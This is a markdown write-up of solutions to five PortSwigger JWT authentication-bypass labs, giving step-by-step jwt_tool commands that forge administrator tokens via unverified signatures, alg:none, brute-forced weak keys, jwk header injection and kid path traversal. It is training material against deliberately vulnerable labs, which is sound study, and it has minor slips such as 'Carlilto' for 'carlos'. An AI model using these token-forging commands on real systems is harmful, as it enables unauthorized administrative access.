<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-unverified-signature):<br>JWT authentication bypass via unverified signature

</summary>

This lab uses a JWT-based mechanism for handling sessions. Due to implementation flaws, the server doesn't verify the signature of any JWTs that it receives.<br>
To solve the lab, modify your session token to gain access to the admin panel at `/admin`, then delete the user `carlos`.<br>
You can log in to your own account using the following credentials: `wiener:peter`

- Solution

    1. Log in as `wiener:peter`.
    2. Notice in the requests the cookie is a JWT token.
    3. Try accessing `/admin`, export (**`x4`**) the request.
    4. Run `jwt_tool`.
        ```sh
        jwt_tool.py -r request.txt
        ```
        Observe the decoded token values.
    5. Run the following.
        ```sh
        jwt_tool.py -r request.txt -I -pc sub -pv administrator -v
        ```
    6. Go back to mitmproxy, observer the request that was sent using jwt_tool. Copy the cookie value and paste it to browser.
    7. Access `/admin` panel and delete Carlilto.

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification):<br>JWT authentication bypass via flawed signature verification

</summary>

This lab uses a JWT-based mechanism for handling sessions. The server is insecurely configured to accept unsigned JWTs.<br>
To solve the lab, modify your session token to gain access to the admin panel at `/admin`, then delete the user carlos.<br>
You can log in to your own account using the following credentials: `wiener:peter`

- Solution

    1. Log in as `wiener:peter`.
    2. Notice in the requests the cookie is a JWT token.
    3. Try accessing `/admin`, export (**`x4`**) the request.
    4. Run `jwt_tool`.
        ```sh
        jwt_tool.py -r request.txt
        ```
        Observe the decoded token values.
    5. Run the following.
        ```sh
        jwt_tool.py -r request.txt -I -pc sub -pv administrator -v -X a
        ```
        alg:none exploit option was chosen.
    6. Go back to mitmproxy, observer the request that was sent using jwt_tool. Copy the cookie value and paste it to browser.
    7. Access `/admin` panel and delete Carlilto.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key):<br>JWT authentication bypass via weak signing key

</summary>

This lab uses a JWT-based mechanism for handling sessions. It uses an extremely weak secret key to both sign and verify tokens. This can be easily brute-forced using a [wordlist of common secrets](https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list).<br>
To solve the lab, first brute-force the website's secret key. Once you've obtained this, use it to sign a modified session token that gives you access to the admin panel at `/admin`, then delete the user `carlos`.<br>
You can log in to your own account using the following credentials: `wiener:peter`

- Solution

    1. Log in as `wiener:peter`.
    2. Notice in the requests the cookie is a JWT token.
    3. Try accessing `/admin`, export (**`x4`**) the request.
    4. Run `jwt_tool`.
        ```sh
        jwt_tool.py -r request.txt
        ```
        Observe the decoded token values.
    5. Since there is no signature we have to make one and use a dictionary to crack it.
        ```sh
        jwt_tool.py -r request.txt -C -d jwt.secrets.list
        ```
    6. Once the correct key is found use it to make a request.
        ```sh
        jwt_tool.py -r request.txt -S hs256 -p "secret1" -I -pc sub -pv administrator -v
        ```
    7. Go back to mitmproxy, observer the request that was sent using jwt_tool. Copy the cookie value and paste it to browser.
    8. Access `/admin` panel and delete Carlilto.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jwk-header-injection):<br>JWT authentication bypass via jwk header injection

</summary>

This lab uses a JWT-based mechanism for handling sessions. The server supports the `jwk` parameter in the JWT header. This is sometimes used to embed the correct verification key directly in the token. However, it fails to check whether the provided key came from a trusted source.<br>
To solve the lab, modify and sign a JWT that gives you access to the admin panel at `/admin`, then delete the user `carlos`.<br>
You can log in to your own account using the following credentials: `wiener:peter`

- Solution

    1. Log in as `wiener:peter`.
    2. Notice in the requests the cookie is a JWT token.
    3. Try accessing `/admin`, export (**`x4`**) the request.
    4. Run `jwt_tool`.
        ```sh
        jwt_tool.py -r request.txt
        ```
        Observe the decoded token values.
    5. After some futile attempts one should examine the JWT closer at [jwt.io](https://jwt.io/).
    6. Change `sub` and `kid` to proper values.
        ```sh
        jwt_tool.py -r request.txt -I -pc sub -pv administrator -hc kid -hv jwt_tool -v -X i
        ```
    7. Go back to mitmproxy, observer the request that was sent using jwt_tool. Copy the cookie value and paste it to browser.
    8. Access `/admin` panel and delete Carlilto.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-kid-header-path-traversal):<br>JWT authentication bypass via kid header path traversal

</summary>

This lab uses a JWT-based mechanism for handling sessions. In order to verify the signature, the server uses the `kid` parameter in JWT header to fetch the relevant key from its filesystem.<br>
To solve the lab, forge a JWT that gives you access to the admin panel at `/admin`, then delete the user `carlos`.<br>
You can log in to your own account using the following credentials: `wiener:peter`

- Solution

    1. Log in as `wiener:peter`.
    2. Notice in the requests the cookie is a JWT token.
    3. Try accessing `/admin`, export (**`x4`**) the request.
    4. Run `jwt_tool`.
        ```sh
        jwt_tool.py -r request.txt
        ```
        Observe the decoded token values.
    5. After some futile attempts one should examine the JWT closer at [jwt.io](https://jwt.io/).
    6. Change `sub` and `kid` to proper values.
        ```sh
        jwt_tool.py -r request.txt -I -hc kid -hv '../../../dev/null' -pc sub -pv administrator -S hs256 -v
        ```
    7. Go back to mitmproxy, observer the request that was sent using jwt_tool. Copy the cookie value and paste it to browser.
    8. Access `/admin` panel and delete Carlilto.

</details>

> [!NOTE]
> *[JWT uses Base64url, which is slightly different from Base64.](https://stackoverflow.com/questions/58341833/why-base64-is-used-in-jwts#answer-58344036)*
